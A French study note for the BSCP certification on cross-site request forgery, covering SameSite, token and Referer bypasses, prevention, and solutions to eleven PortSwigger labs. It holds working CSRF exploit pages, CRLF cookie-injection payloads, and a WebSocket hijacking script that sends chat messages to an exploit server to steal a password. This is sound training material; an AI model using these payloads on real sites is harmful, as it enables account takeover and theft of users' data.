---
tags: [bscp, client-side, csrf]
niveau: practitioner
statut: en cours
---
# Cross-site request forgery (CSRF)

## En bref
- Définition : un site externe pousse le navigateur de la victime à émettre une requête authentifiée vers l'application cible à son insu.
- Cause : l'application s'appuie sur un cookie de session ajouté automatiquement par le navigateur, sans preuve supplémentaire que la requête vient bien du site légitime.
- Impact : la victime exécute une action sensible qu'elle n'a pas déclenchée (changer son e-mail, son mot de passe, faire un virement). Sur un compte à privilèges, cela peut suffire à prendre la main sur l'application.
- Conditions cumulatives : une action intéressante, une authentification basée uniquement sur le cookie, aucun paramètre que l'attaquant ne puisse deviner.

## Comprendre

### Les trois conditions
Une faille CSRF n'existe que si les trois tiennent ensemble.
1. Action pertinente. Modification de données propres à l'utilisateur, ou action à privilège si on vise un compte admin.
2. Session suivie uniquement par cookie. Aucun jeton applicatif, aucune revérification de mot de passe, aucun second facteur.
3. Aucun paramètre imprévisible. L'attaquant doit pouvoir construire la requête sans rien deviner (sans connaître le mot de passe actuel, par exemple).

### Trois défenses principales
- Jeton CSRF : valeur unique, secrète et imprévisible, générée côté serveur et exigée sur chaque action sensible. C'est la protection centrale, à condition d'être correctement implémentée.
- Cookie `SameSite` : le navigateur refuse d'envoyer un cookie de session sur certaines requêtes cross-site, selon l'attribut `Strict`, `Lax` ou `None`.
- Validation du `Referer` : le serveur vérifie que la requête provient de son propre domaine. Moins efficace, souvent contournable.

### Site vs origine
La notion de "site" dans SameSite est plus large que celle d'"origine" dans la same-origin policy.
- Origine = schéma + nom de domaine + port.
- Site = schéma + eTLD+1 (`example.com`, `example.co.uk`), ignore les sous-domaines.

| De | Vers | Même site | Même origine |
| --- | --- | --- | --- |
| `https://example.com` | `https://example.com` | oui | oui |
| `https://app.example.com` | `https://intranet.example.com` | oui | non (sous-domaine) |
| `https://example.com` | `https://example.com:8080` | oui | non (port) |
| `https://example.com` | `https://example.co.uk` | non (eTLD) | non (domaine) |
| `https://example.com` | `http://example.com` | non (schéma) | non (schéma) |

Une requête peut être same-site tout en étant cross-origin. Deux sous-domaines frères comptent comme same-site : c'est la porte d'entrée du bypass par sibling domain.

### Niveaux SameSite
| Niveau | Cookie envoyé en cross-site | Usage | Risque CSRF |
| --- | --- | --- | --- |
| `Strict` | jamais | sessions à forte sensibilité | très faible, mais contournable par gadget same-site |
| `Lax` | uniquement sur navigation top-level en GET | défaut si l'attribut est absent (Chrome depuis 2021) | GET non protégé, method override possible |
| `None` | toujours, exige `Secure` | cookie de suivi, contexte tiers intentionnel | CSRF classique si pas d'autre défense |

Un cookie sans attribut `SameSite` prend `Lax` dans Chrome, mais garde l'ancien comportement `None` dans certains serveurs ou navigateurs non à jour. Vérifier le comportement réel plutôt que la documentation.

### Jeton CSRF en pratique
Transmission typique dans un champ caché de formulaire :
```html
<form name="change-email-form" action="/my-account/change-email" method="POST">
    <input required type="email" name="email" value="example@normal-website.com">
    <input required type="hidden" name="csrf" value="50FaWgdOhi9M9wyna8taR1k3ODOR8d6u">
    <button type='submit'>Update email</button>
</form>
```
Le serveur refuse l'action si le jeton reçu ne correspond pas au jeton lié à la session en cours. Bien implémenté, c'est la défense la plus solide. Les failles qui permettent de la contourner viennent presque toutes d'un lien incorrect entre jeton et session.

### Générer l'exploit avec Burp
Le générateur intégré à Burp Suite Professional évite d'écrire le HTML à la main :
1. Clic droit sur la requête cible dans l'historique Proxy ou Repeater.
2. Engagement tools / Generate CSRF PoC.
3. Cocher "Include auto-submit script", puis Regenerate.
4. Copier le HTML dans l'exploit server, ajuster l'e-mail, Store.
5. View exploit pour vérifier que la requête part correctement avec sa propre session, puis Deliver exploit to victim.

## Types et variantes
| Type | Idée clé | Condition côté serveur | Niveau |
| --- | --- | --- | --- |
| Pas de jeton | aucune protection | cookie de session seul | Apprentice |
| Jeton validé seulement en POST | GET contourne la validation | la route accepte GET | Practitioner |
| Jeton validé seulement si présent | supprimer le paramètre contourne | validation conditionnelle | Practitioner |
| Jeton non lié à la session | injecter le jeton d'un autre compte | pool de jetons partagé | Practitioner |
| Jeton lié à un cookie annexe | injection de cookie + jeton attaquant | token lié à `csrfKey` au lieu de `session` | Practitioner |
| Jeton dupliqué dans un cookie (double submit) | poser cookie et paramètre à la même valeur arbitraire | aucun état serveur | Practitioner |
| SameSite Lax, method override | GET top-level `?_method=POST` | framework qui lit le pseudo-verbe | Practitioner |
| SameSite Strict, redirection côté client | gadget same-site qui construit l'URL | redirection JS à paramètre contrôlé | Practitioner |
| SameSite Strict, sibling domain | XSS sur domaine frère + WebSocket same-site | eTLD+1 partagé, XSS exploitable | Expert |
| Referer validé si présent | supprimer l'en-tête via `meta referrer` | validation conditionnelle à la présence | Practitioner |
| Referer validé par sous-chaîne | `history.pushState` + `unsafe-url` | match par `in` ou `startsWith` | Practitioner |

## Comment détecter
Checklist ordonnée pour une revue CSRF en examen, à faire endpoint par endpoint dans Burp Repeater avec sa propre session.

1. Lister les actions state-changing : `change-email`, `change-password`, `add-user`, `transfer`, `delete`, toute route qui modifie l'état.
2. Caractériser chaque action sur une requête valide :
	- Verbe HTTP, chemin, content-type du body.
	- Jeton CSRF : nom, emplacement (body, header, cookie).
	- Cookie de session : nom, attribut `SameSite` du `Set-Cookie` initial.
	- Cookies annexes liés au jeton (`csrfKey`, `csrf` séparés du `session`).
	- `Referer` envoyé et politique de validation serveur.
	- CORS si l'action passe par `fetch` avec credentials.
3. Tester le jeton, un envoi par variante, comparer status et body :
	- Requête d'origine : `302` ou `200` de référence.
	- Jeton altéré d'un caractère : `400 "Invalid CSRF token"` attendu.
	- Paramètre du jeton supprimé (ligne et Content-Length recalculé) : `302` révèle une validation conditionnelle à la présence.
	- Jeton d'une seconde session réinjecté : `302` révèle un jeton non lié à la session.
	- Cookie `csrfKey` modifié, jeton inchangé : `400` confirme la liaison du jeton au cookie annexe.
	- POST basculé en GET, paramètres en query string : `302` révèle une validation conditionnelle à la méthode. Essayer `?_method=POST` si le framework route sur ce paramètre.
4. Tester la validation du `Referer` :
	- `Referer: https://evil.net/foo` : `400` si le header est validé.
	- `Referer` supprimé : `302` révèle une validation conditionnelle à la présence.
	- `Referer: https://evil.net/?<lab-domain>` : `302` révèle une validation par sous-chaîne.
	- `Referer: https://<lab-domain>.attacker.net/` : `302` révèle un match par préfixe.
5. Caler SameSite et la méthode de livraison :
	- `SameSite=None` : POST cross-site classique, `<form>` auto-submit.
	- `SameSite=Lax` ou défaut Chrome : POST cross-site bloqué. GET top-level via `document.location =` ou `<form method="GET">`, et `?_method=POST` si routé.
	- `SameSite=Strict` : gadget same-site (redirection côté client, open-redirect, XSS sur sous-domaine) qui déclenche la requête cible depuis le site.
	- `<img src=...>` envoie les cookies `SameSite=None`, pas ceux en `Lax` ou `Strict` : sous-ressource, pas navigation top-level.
6. Noter status et corps à chaque envoi. Le premier `302` sur une variante défensive désactivée signe la faille.

## Comment exploiter (principe)

### Exploit HTML de base
Formulaire caché qui pointe vers l'action vulnérable, auto-soumis au chargement de la page :
```html
<html>
  <body>
    <form action="https://vulnerable-website.com/email/change" method="POST">
      <input type="hidden" name="email" value="pwned@evil-user.net">
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
```
Déroulé côté victime : chargement de la page attaquante, soumission du formulaire, navigateur qui joint le cookie de session, serveur qui exécute l'action.

Si l'action accepte GET, une ligne suffit :
```html
<img src="https://vulnerable-website.com/email/change?email=pwned@evil-user.net">
```

### Chaînage pour contourner une défense
Quand une seule requête ne suffit pas (jeton lié à un cookie annexe, double submit), l'exploit chaîne :
1. Pose du cookie attaquant chez la victime via CRLF, XSS sous-domaine ou application sœur.
2. Soumission du formulaire CSRF classique une fois le cookie posé.
L'ordre importe : déclencher la pose du cookie avant le `submit()`, souvent via `onerror` d'un `<img>` qui échoue à charger.

### Livraison à la victime
- HTML hébergé sur l'exploit server PortSwigger, puis `Deliver exploit to victim` pour notifier le bot.
- En environnement réel : lien envoyé par message, commentaire sur un site tiers, injection dans un contenu visité.
- Pour un exploit entièrement en GET, une URL suffit, sans HTML tiers.

## Catalogue de payloads
`LAB` désigne l'application cible, `EXPLOIT` le serveur d'exploit contrôlé par l'attaquant, `SIBLING` un domaine frère de la cible. Les exemples ciblent un changement d'e-mail.

### Exploit HTML de base
| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| `<form method="POST" action="https://LAB/change-email"><input name="email" value="a@b.c"></form><script>document.forms[0].submit()</script>` | action en POST, aucun jeton | e-mail modifié après la visite de la victime | cookie `SameSite=Strict` ou `Lax` : non envoyé en POST cross-site |
| `<img src="https://LAB/change-email?email=a@b.c">` | action acceptée en GET | requête GET visible dans les logs de la cible | cookie `Lax` non envoyé sur une sous-ressource, GET obligatoire |
| `<script>document.location="https://LAB/change-email?email=a@b.c"</script>` | action acceptée en GET, cookie `Lax` | navigation top-level, cookie envoyé | inutile avec Strict, GET obligatoire |

### Bypass de validation du jeton
| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| même formulaire avec `method="GET"` | le jeton n'est vérifié qu'en POST | action exécutée sans jeton | échoue si la route refuse GET |
| formulaire POST sans champ `csrf` | validation seulement si le paramètre est présent | action exécutée | échoue si l'absence est rejetée |
| `<input name="csrf" value="JETON_ATTAQUANT">` | jetons non liés à la session | action exécutée | échoue si le jeton est lié à la session ou à usage unique |
| pose de `csrfKey=CLE_ATTAQUANT` puis `csrf=JETON_ATTAQUANT` | jeton lié à un cookie qui n'est pas celui de session | action exécutée | exige une injection de cookie |
| pose de `csrf=VALEUR` puis champ `csrf=VALEUR` | double-submit sans lien serveur | action exécutée | exige une injection de cookie |

### Bypass SameSite
| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| `https://LAB/change-email?_method=POST&email=a@b.c` via `document.location` | `Lax`, framework qui lit `_method` | le serveur traite la requête comme un POST | le framework doit gérer le method override |
| `postId=1/../../my-account/change-email?email=a@b.c%26submit=1` sur la page de redirection | `Strict`, gadget de redirection côté client | la redirection est émise depuis le site, le cookie part | GET obligatoire, le chemin doit être repris tel quel par le script |
| script reflété sur `SIBLING` qui ouvre `new WebSocket("wss://LAB/chat")` | `Strict`, handshake sans jeton | messages privés reçus, à exfiltrer vers `EXPLOIT` | exige une XSS sur un domaine same-site, handshake protégé par jeton : échec |

Chrome applique `Lax` par défaut aux cookies sans attribut, avec une tolérance de 2 minutes pour les POST top-level après la pose du cookie.

### Bypass de validation du Referer
| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| `<meta name="referrer" content="no-referrer">` | l'absence de Referer est tolérée | action exécutée | rejet si le Referer est obligatoire |
| `<meta name="referrer" content="unsafe-url">` puis `history.pushState("","","/?LAB")` | validation par sous-chaîne | le Referer contient le domaine cible | échoue si la validation compare l'hôte exact |
| exploit servi depuis `https://LAB.EXPLOIT/` | validation par `startsWith` | le Referer commence par l'hôte attendu | exige un domaine avec sous-domaines à soi |

`unsafe-url` est nécessaire parce que le navigateur retire la query du Referer par défaut sur une requête cross-origin.

### CRLF pour injection de cookie
| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| `/?search=x%0d%0aSet-Cookie:%20csrfKey=CLE%3b%20SameSite=None` | valeur reflétée dans un en-tête de réponse | cookie posé dans le navigateur de la victime | les frameworks récents filtrent CR et LF |
| `<img src="URL_CRLF" onerror="document.forms[0].submit()">` | enchaîner pose du cookie puis envoi du formulaire | le formulaire part après la pose | l'image doit échouer à charger pour déclencher `onerror` |

### Encodage d'URL
| Séquence | Caractère | Quand l'utiliser |
| --- | --- | --- |
| `%26` | `&` | dans la valeur d'un paramètre pour éviter qu'un décodage fende la valeur en deux params |
| `%3b` | `;` | dans un `Set-Cookie` injecté, pour attacher `SameSite=None` à la même directive |
| `%3F` | `?` | dans un chemin, pour qu'une query reste dans la valeur après normalisation |
| `%0d%0a` | CRLF | pour créer un nouvel en-tête dans une valeur reflétée |

### Techniques d'injection de cookie pour CSRF
- CRLF dans un paramètre reflété dans un en-tête de réponse.
- XSS sur un sous-domaine, qui peut écrire un cookie valable pour le domaine parent.
- Pose via une application sœur qui partage le domaine parent.
- La pose doit viser le même nom de cookie que celui que la cible vérifie, et la portée (Domain, Path) doit couvrir l'endpoint.

## Pièges et points d'attention BSCP
- Tester l'exploit sur soi avec `View exploit` avant `Deliver exploit to victim`. Un auto-submit qui échoue silencieusement ne renvoie rien côté bot.
- Pour automatiser la livraison, l'exploit server répond `302 /deliver-to-victim` sur le click `Deliver`. Suivre la redirection explicitement, sinon le bot n'est jamais notifié.
- Ne jamais poser un email cible en `@web-security-academy.net` : rejeté sans message côté admin dans plusieurs labs, l'exploit paraît cassé alors qu'il marche.
- Un `&` qui doit rester dans la valeur d'un paramètre parent s'encode en `%26`. Sans ça, `searchParams.get()` coupe la valeur au premier `&` et perd `submit=1` ou tout champ suivant.
- Pour une validation `Referer` par sous-chaîne, modifier l'URL affichée avec `history.pushState("", "", "/?<lab-id>...")` et poser `<meta name="referrer" content="unsafe-url">`. Sinon le navigateur n'envoie que l'origine.
- `<img>` suffit pour un POST cross-site en `SameSite=None`. Pour `Lax` ou `Strict`, basculer sur une navigation top-level : `<form>` auto-submit ou `document.location = ...`.
- `document.location = ...` quitte la page. Utile pour un GET top-level isolé. Pour enchaîner plusieurs requêtes (cookie posé via `<img>` puis form submit), garder un `<form method="POST">` auto-submit qui laisse la page active.
- Un jeton nouvellement émis invalide parfois les anciens de la même session. Garder jeton et cookie capturés au même instant.
- Un cookie `csrfKey` ou `csrf` séparé du `session` signale une liaison du jeton au mauvais cookie. Chercher ensuite une primitive pour poser un cookie chez la victime : CRLF dans un header reflété (`?search=foo%0d%0aSet-Cookie:%20csrfKey=...`), XSS sur un sous-domaine, `X-Forwarded-Host` reflété dans un `Set-Cookie`.
- `View exploit` tourne avec la session de l'attaquant, `Deliver` avec celle du bot. Un exploit qui passe chez soi et échoue chez le bot vient presque toujours d'une divergence : e-mail identique au sien, jeton volé invalidé, cookie annexe non reposé parce que l'injection échoue chez le bot.
- Les labs n'exigent jamais plus d'une faille principale. Si l'exploit semble demander trois primitives, une étape plus simple a été ratée.

## Prévention

### Jeton CSRF bien lié à la session
- Valeur unique par session, imprévisible (générateur cryptographique), stockée côté serveur avec le binding à la session.
- Vérifiée pour toute action sensible, indépendamment du verbe HTTP.
- Rejet explicite si le paramètre est absent, altéré, ou si le jeton ne correspond pas à la session courante.
- Ne jamais reposer sur un pool de jetons partagé entre comptes.
- Ne jamais lier le jeton à un cookie autre que celui de session.
- Fuir le double-submit sans état serveur : la seule égalité cookie/paramètre est bypassable si l'attaquant peut poser un cookie chez la victime.

### SameSite bien configuré
- Session sensible : `SameSite=Strict`, qui bloque toute inclusion cross-site, même sur navigation top-level.
- Session courante avec usages cross-site légitimes : `SameSite=Lax`, jamais `None`, et prévoir une protection par jeton derrière.
- `SameSite=None` réservé aux cookies qui ne portent pas de pouvoir (suivi, préférences publiques).
- Le flag `Secure` est obligatoire avec `None` dans les navigateurs récents.

### Validation du Referer
- Comparer l'origine complète (schéma + host + port), pas une sous-chaîne, pas un préfixe.
- Rejeter les requêtes sans Referer, sauf cas documentés.
- Ne jamais être la seule défense : combiner avec un jeton.

### Défense en profondeur
- Second facteur ou reconfirmation du mot de passe sur les actions à fort impact.
- Rotation du jeton à chaque action.
- Verrouillage de session court sur les actions sensibles (re-auth récent exigé).

## Labs PortSwigger
- [x] Apprentice
- [x] Practitioner
- [ ] Expert

## Journal des labs

### Lab 1 - CSRF vulnerability with no defenses
*CSRF vulnerability with no defenses* - Apprentice

Formulaire de changement d'e-mail sans aucune protection.
#### Solution
1. Capturer dans Burp la requête `POST /my-account/change-email` depuis l'UI après login `wiener:peter`.
2. Générer le PoC CSRF : clic droit sur la requête, Engagement tools / Generate CSRF PoC, cocher l'auto-submit, Regenerate. Alternative sans Pro :
   ```html
   <form method="POST" action="https://<lab-id>.web-security-academy.net/my-account/change-email">
     <input type="hidden" name="email" value="pwned@attacker-exploit.net">
   </form>
   <script>document.forms[0].submit();</script>
   ```
3. Coller dans `responseBody` de l'exploit server, Store, View exploit pour valider sur soi, puis Deliver exploit to victim.

### Lab 2 - CSRF where token validation depends on request method
*CSRF where token validation depends on request method* - Practitioner

La validation n'est appliquée qu'aux POST.
#### Solution
1. En Repeater avec la session wiener : `POST /my-account/change-email` avec `csrf=INVALID` renvoie `400 "Invalid CSRF token"`. La protection est bien là en POST.
2. `GET /my-account/change-email?email=sanity@foo.net` sans aucun jeton renvoie `302 Found`, e-mail changé. La route accepte GET sans validation.
3. Exploit :
   ```html
   <html><body>
     <img src="https://<lab-id>.web-security-academy.net/my-account/change-email?email=pwned@attacker-exploit.net">
   </body></html>
   ```
4. Store, Deliver. Le navigateur du bot émet le GET cross-site avec la session admin (`SameSite=None`), e-mail admin changé.

### Lab 3 - CSRF where token validation depends on token being present
*CSRF where token validation depends on token being present* - Practitioner

La validation n'est appliquée que si le paramètre est présent.
#### Solution
1. Login `wiener:peter`, capturer la requête `POST /my-account/change-email` dans le Proxy.
2. En Repeater, trois envois :
   - Requête d'origine avec jeton valide : `302`.
   - `csrf=AAA` : `400 "Invalid CSRF token"`.
   - Paramètre `csrf` entièrement supprimé (ligne et Content-Length recalculés) : `302`, e-mail changé.
3. Exploit HTML :
   ```html
   <html><body>
     <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
       <input type="hidden" name="email" value="pwned@attacker-exploit.net">
     </form>
     <script>document.forms[0].submit();</script>
   </body></html>
   ```
4. Store, Deliver.

### Lab 4 - CSRF where token is not tied to user session
*CSRF where token is not tied to user session* - Practitioner

Les jetons sont valides pour n'importe quelle session.
#### Solution
1. Login `wiener:peter`, `GET /my-account`, extraire la valeur du champ `csrf` dans le formulaire change-email (ex : `T0Y3lt2gbZdkYnCOQl5YDRmgnyOLvqew`).
2. Preuve du bypass : seconde session navigateur, login `carlos:montoya`, puis en Repeater `POST /my-account/change-email` avec le cookie de carlos mais le jeton de wiener. Résultat : `302`, e-mail de carlos modifié.
3. Exploit :
   ```html
   <html><body>
     <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
       <input type="hidden" name="email" value="pwned@attacker-exploit.net">
       <input type="hidden" name="csrf" value="<jeton wiener>">
     </form>
     <script>document.forms[0].submit();</script>
   </body></html>
   ```
4. Store, Deliver. Le bot admin charge la page, le navigateur envoie le POST avec le cookie admin et le jeton wiener. Serveur accepte, e-mail admin modifié.

### Lab 5 - CSRF where token is tied to non-session cookie
*CSRF where token is tied to non-session cookie* - Practitioner

Le jeton est lié à `csrfKey`, cookie séparé du `session`.
#### Solution
1. Login `wiener:peter`. Observer dans Burp :
   - Cookie `csrfKey=<K>` distinct de `session`.
   - Champ `csrf=<T>` dans le formulaire. `<T>` reste identique tant que `<K>` ne change pas.
2. Confirmer la CRLF injection sur le paramètre `search` :
   ```http
   GET /?search=foo%0d%0aSet-Cookie:%20csrfKey=INJECTED%3b%20SameSite=None HTTP/1.1
   ```
   Réponse contient `Set-Cookie: csrfKey=INJECTED; SameSite=None; Secure; HttpOnly`.
3. Exploit HTML qui chaîne pose du cookie puis submit :
   ```html
   <html><body>
     <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
       <input type="hidden" name="email" value="pwned@attacker-exploit.net">
       <input type="hidden" name="csrf" value="<T>">
     </form>
     <img src="https://<lab-id>.web-security-academy.net/?search=foo%0d%0aSet-Cookie:%20csrfKey=<K>%3b%20SameSite=None" onerror="document.forms[0].submit()">
   </body></html>
   ```
   L'`<img>` déclenche la pose du cookie, `onerror` ne se déclenche qu'après traitement des `Set-Cookie`, puis `submit()` part avec le `csrfKey=<K>` injecté, le cookie de session victime, et `csrf=<T>` dans le body.
4. Store, Deliver. Suivre `/deliver-to-victim` si le lab tarde à valider.

### Lab 6 - CSRF where token is duplicated in cookie
*CSRF where token is duplicated in cookie* - Practitioner

Protection "double submit" : le serveur vérifie seulement que cookie `csrf` et paramètre `csrf` correspondent.
#### Solution
1. Login `wiener:peter`. Observer :
   - Cookie `csrf=<X>` distinct de `session`.
   - Champ `csrf=<X>` dans le formulaire, valeur identique au cookie.
2. En Repeater, remplacer la paire par une valeur arbitraire identique des deux côtés :
   ```http
   POST /my-account/change-email
   Cookie: csrf=fake; session=<wiener>

   email=foo@bar.net&csrf=fake
   ```
   Résultat : `302`. Le serveur ne regarde que l'égalité.
3. Confirmer la CRLF injection :
   ```http
   GET /?search=foo%0d%0aSet-Cookie:%20csrf=INJECTED%3b%20SameSite=None HTTP/1.1
   ```
4. Exploit :
   ```html
   <html><body>
     <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
       <input type="hidden" name="email" value="pwned@attacker-exploit.net">
       <input type="hidden" name="csrf" value="fake">
     </form>
     <img src="https://<lab-id>.web-security-academy.net/?search=foo%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None" onerror="document.forms[0].submit()">
   </body></html>
   ```
   La valeur `fake` est arbitraire, elle doit juste être identique dans l'URL d'injection et dans le champ du formulaire.
5. Store, Deliver.

### Lab 7 - SameSite Lax bypass via method override
*SameSite Lax bypass via method override* - Practitioner

Le framework route sur un paramètre `_method`, ce qui déplace la validation du jeton.
#### Solution
1. Cookie `session` en `SameSite=Lax` (ou sans attribut, Chrome bascule en Lax par défaut).
2. `POST /my-account/change-email` est protégé par un jeton CSRF valide.
3. L'application tourne sur un framework (type Symfony) qui accepte `_method` pour surcharger la méthode HTTP de routage. Un GET `...?_method=POST` est routé sur le handler POST, mais côté navigateur reste un GET.
4. `Lax` autorise les cookies sur une navigation top-level en GET, le cookie session part.
5. Sur ce handler "POST virtuel", le jeton CSRF n'est pas vérifié (la validation dépend du vrai verbe HTTP, pas du verbe routé). Bypass.
6. Exploit :
   ```html
   <script>
     document.location = "https://<lab-id>.web-security-academy.net/my-account/change-email?_method=POST&email=pwned@attacker-exploit.net";
   </script>
   ```
7. Store, View exploit, Deliver.

### Lab 8 - SameSite Strict bypass via client-side redirect
*SameSite Strict bypass via client-side redirect* - Practitioner

Le lab contient un gadget : `redirectOnConfirmation` qui construit `/post/<postId>` depuis la query string.
#### Solution
1. Login `wiener:peter`. Confirmer que `session` est bien `SameSite=Strict`. Noter la route cible `POST /my-account/change-email` et le champ caché requis du formulaire : `<input required hidden name='submit' value='1'>`.
2. Preuve que la route accepte GET avec `submit=1`, en Repeater avec le cookie wiener :
   ```http
   GET /my-account/change-email?email=sanity@foo.net&submit=1
   Cookie: session=<wiener>
   ```
   - Sans `submit=1` : `400 "Missing parameter: 'submit'"`.
   - Avec : `302 Location: /my-account?id=wiener`, e-mail changé. La route traite un GET comme un POST tant que `submit=1` est présent.
3. Construire la payload `postId` :
   ```
   postId=1/../../my-account/change-email?email=hacker%40attacker-exploit.net%26submit=1
   ```
   - `%26` (au lieu de `&`) empêche que `&submit=1` soit interprété comme un deuxième query param de `/post/comment/confirmation`. Sans ça, `searchParams.get("postId")` perd `submit=1`.
   - Après décodage par `searchParams.get`, la valeur devient `1/../../my-account/change-email?email=hacker@attacker-exploit.net&submit=1`.
   - `window.location = '/post/' + postId` donne `/post/1/../../my-account/change-email?email=hacker@attacker-exploit.net&submit=1`, normalisé par le navigateur en `/my-account/change-email?email=hacker@attacker-exploit.net&submit=1`.
4. Exploit HTML :
   ```html
   <script>
     document.location = "https://<lab-id>.web-security-academy.net/post/comment/confirmation?postId=1/../../my-account/change-email?email=hacker%40attacker-exploit.net%26submit=1";
   </script>
   ```
5. Store, View exploit (chaîne technique validée sur soi), Deliver exploit to victim.

### Lab 9 - SameSite Strict bypass via sibling domain
*SameSite Strict bypass via sibling domain* - Expert

Cross-Site WebSocket Hijacking via XSS sur un sibling.
#### Solution
1. Reconnaissance. `/chat` sans authentification expose un formulaire qui pointe vers `wss://<lab-id>.web-security-academy.net/chat` et charge `/resources/js/chat.js`. À l'ouverture de la WebSocket, le client envoie `READY` et le serveur rejoue l'historique.
2. Trouver le sibling. `GET /resources/js/chat.js` porte `Access-Control-Allow-Origin: https://cms-<lab-id>.web-security-academy.net`. Ce sibling partage l'eTLD+1 `web-security-academy.net`, donc une requête de `cms-<lab-id>...` vers `<lab-id>...` est same-site : Strict envoie le cookie `session` de la victime sur une WebSocket initiée depuis le sibling.
3. XSS reflétée sur le sibling. `GET https://cms-<lab-id>.web-security-academy.net/login?username=X&password=x` renvoie `<p>Invalid username: X</p>` sans échappement. Le serveur accepte GET autant que POST, donc la XSS se déclenche via simple navigation top-level.
4. Script CSWSH à injecter :
   ```js
   var ws = new WebSocket("wss://<lab-id>.web-security-academy.net/chat");
   ws.onmessage = function(e) {
       fetch("https://<exploit-id>.exploit-server.net/exfil?d=" + encodeURIComponent(e.data));
   };
   ws.onopen = function() { ws.send("READY"); };
   ```
5. URL-encoder entièrement `<script>...</script>` et le poser dans `username`.
6. Exploit HTML :
   ```html
   <script>
     document.location = "https://cms-<lab-id>.web-security-academy.net/login?username=<URL-ENCODED-SCRIPT>&password=x";
   </script>
   ```
7. Store, Deliver, consulter `/log` sur l'exploit server. Les messages exfiltrés apparaissent comme des `GET /exfil?d=...` depuis l'IP de la victime. URL-décoder pour obtenir des objets JSON du type `{"user":"Hal Pline","content":"No problem carlos, it's <password>"}`.
8. Login `carlos:<password>` sur `/login`. Le lab bascule à Solved après visite authentifiée de `/my-account?id=carlos`.

### Lab 10 - CSRF where Referer validation depends on header being present
*CSRF where Referer validation depends on header being present* - Practitioner

La validation du Referer est désactivée si le header est absent.
#### Solution
1. Login `wiener:peter`. Capturer `POST /my-account/change-email`. Observer : cookie `session` en `SameSite=None`, pas de jeton CSRF (seulement `email`).
2. Caractériser la validation en Repeater avec le cookie wiener :
   - Referer qui ne commence pas par l'origine du lab : `400 "Invalid referer header"`.
   - Referer entièrement supprimé : `302 Location: /my-account?id=wiener`, e-mail changé.
   La validation ne s'applique que si le header est présent.
3. Dans l'exploit, forcer le navigateur à ne pas envoyer de Referer. `<meta name="referrer" content="no-referrer">` dans le `<head>` suffit : toutes les requêtes émises par la page ne portent aucun Referer.
4. Exploit :
   ```html
   <html>
   <head>
     <meta name="referrer" content="no-referrer">
   </head>
   <body>
     <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
       <input type="hidden" name="email" value="pwned@attacker-exploit.net">
     </form>
     <script>document.forms[0].submit();</script>
   </body>
   </html>
   ```
5. Store, View exploit pour auto-test (e-mail wiener change), remettre un e-mail différent, Deliver.

### Lab 11 - CSRF with broken Referer validation
*CSRF with broken Referer validation* - Practitioner

La validation cherche le domaine du lab comme sous-chaîne du Referer, sans vérifier l'origine.
#### Solution
1. Login `wiener:peter`. Observer : cookie `session` en `SameSite=None`. Attention : même `POST /login` exige un Referer qui contient le lab domain, sinon `400 "Invalid referer header"`. En Repeater, ajouter `Referer: https://<lab-id>.web-security-academy.net/login` pour compléter la session.
2. Caractériser la validation sur `POST /my-account/change-email` :
   - `Referer: https://evil.net/foo` : `400 "Invalid referer header"`.
   - Referer supprimé : `400 "Invalid referer header"` (contrairement au lab précédent, l'absence est aussi rejetée).
   - `Referer: https://evil.net/?<lab-id>.web-security-academy.net` : `302`, e-mail changé.
   Validation bancale : `if lab_domain in referer`. On fait passer le lab-id en query string d'un autre domaine.
3. Faire porter au navigateur de la victime un Referer qui contient le lab-id. Deux obstacles :
   - La Referrer Policy par défaut des navigateurs modernes sur une requête cross-origin est `strict-origin-when-cross-origin` : seul le scheme+host+port est envoyé, pas le path ni la query. Forcer `unsafe-url` pour que le Referer complet soit transmis.
   - L'URL de l'exploit (`/exploit`) ne contient pas le lab-id. Utiliser `history.pushState()` pour modifier l'URL affichée du document avant le submit, afin que le Referer transmis contienne `/?<lab-id>...web-security-academy.net`.
4. Exploit :
   ```html
   <html>
   <head>
     <meta name="referrer" content="unsafe-url">
   </head>
   <body>
     <script>
       history.pushState("", "", "/?<lab-id>.web-security-academy.net");
     </script>
     <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
       <input type="hidden" name="email" value="pwned@attacker-exploit.net">
     </form>
     <script>document.forms[0].submit();</script>
   </body>
   </html>
   ```
5. Store, View exploit, Deliver.

## Mes notes
- Ordre d'attaque : caractériser le jeton d'abord, puis SameSite, puis Referer, puis chercher un gadget same-site si besoin.
- Toujours tester en Repeater avant d'écrire du HTML : la variante défensive qui tombe donne directement la forme de l'exploit.
- Garder un dossier d'exploits types prêts à adapter : POST auto-submit, GET top-level, `_method=POST`, CRLF + onerror + submit, `history.pushState` + `unsafe-url`.

## Liens
- [[WebSockets]] : CSWSH, utilisé par le bypass sibling domain.
- [[XSS]] : voisin direct pour déclencher une requête same-site depuis un sibling vulnérable.
- [[CORS]] : complément pour les actions passées en `fetch` avec credentials.
- [[Payloads-cheatsheet]] : fiche de payloads CSRF consolidée.
